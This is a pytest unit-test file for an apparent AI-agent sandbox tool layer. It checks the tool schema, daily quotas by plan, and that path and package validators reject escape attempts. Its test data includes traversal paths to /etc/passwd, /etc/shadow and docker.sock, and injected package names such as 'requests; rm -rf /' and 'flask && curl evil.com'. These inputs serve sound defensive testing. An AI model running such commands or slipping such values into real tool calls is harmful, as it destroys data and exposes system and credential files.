"""Unit tests for the sandbox tool surface (path validation + quota gates)."""

from __future__ import annotations

import asyncio

import pytest

from kycai.tools import sandbox as st
from kycai.tools.sandbox import (
    SANDBOX_TOOLS,
    _is_safe_path,
    execute_sandbox_exec,
    execute_sandbox_install,
    execute_sandbox_write_file,
)


class StubRedis:
    def __init__(self) -> None:
        self.store: dict[str, str] = {}

    async def get(self, k):
        return self.store.get(k)

    async def set(self, k, v, ex=None):
        self.store[k] = v

    async def delete(self, k):
        self.store.pop(k, None)

    async def incr(self, k):
        cur = int(self.store.get(k, "0"))
        self.store[k] = str(cur + 1)
        return cur + 1

    async def decr(self, k):
        cur = int(self.store.get(k, "0"))
        self.store[k] = str(cur - 1)
        return cur - 1

    async def expire(self, k, ttl):
        return True


# ── schema sanity ────────────────────────────────────────────────────────────


def test_tool_schema_all_four_tools_exposed():
    names = [t["function"]["name"] for t in SANDBOX_TOOLS]
    assert set(names) == {
        "sandbox_exec",
        "sandbox_write_file",
        "sandbox_read_file",
        "sandbox_install",
    }


# ── path validator ───────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "path",
    [
        "/home/work/foo.py",
        "/home/work/deep/nested/dir/file.txt",
        "/tmp/artefact.bin",
    ],
)
def test_is_safe_path_allows_workdir_and_tmp(path):
    assert _is_safe_path(path)


@pytest.mark.parametrize(
    "path",
    [
        "/etc/passwd",
        "/home/work/../etc/passwd",
        "/home/work/ok/../../etc/passwd",
        "../../etc/shadow",
        "/var/run/docker.sock",
        "",
        "relative.txt",
    ],
)
def test_is_safe_path_rejects_escape_attempts(path):
    assert not _is_safe_path(path)


# ── write_file rejects bad paths ────────────────────────────────────────────


def test_write_file_rejects_escape(monkeypatch):
    async def _run():
        return await execute_sandbox_write_file(
            {"path": "/etc/passwd", "content": "x"},
            tid=1, redis=StubRedis(), plan="admin",
        )

    out = asyncio.run(_run())
    assert out["error"] == "invalid_arguments"


# ── install: shell-injection attempts in package names ─────────────────────


@pytest.mark.parametrize(
    "pkg",
    ["requests; rm -rf /", "flask && curl evil.com", "pkg|bash"],
)
def test_install_rejects_shell_metachars(pkg):
    async def _run():
        return await execute_sandbox_install(
            {"manager": "pip", "packages": [pkg]},
            tid=1, redis=StubRedis(), plan="admin",
        )

    out = asyncio.run(_run())
    assert out["error"] == "invalid_arguments"


# ── quota: zero cap tier ───────────────────────────────────────────────────


def test_exec_blocked_for_free_tier():
    async def _run():
        return await execute_sandbox_exec(
            {"command": "echo hi"},
            tid=1, redis=StubRedis(), plan="free",
        )

    out = asyncio.run(_run())
    assert out["error"] == "quota_exceeded"


def test_exec_blocked_at_cap(monkeypatch):
    """Pro has 100/day; pre-seed counter to 100 → next call blocks."""
    r = StubRedis()

    async def _run():
        # Pre-seed to 100 (cap for pro)
        from datetime import datetime, timezone
        key = f"sandbox:ops:1:{datetime.now(timezone.utc).strftime('%Y-%m-%d')}"
        r.store[key] = "100"
        return await execute_sandbox_exec(
            {"command": "echo hi"},
            tid=1, redis=r, plan="pro",
        )

    out = asyncio.run(_run())
    assert out["error"] == "quota_exceeded"
    assert "100/day" in out["detail"]
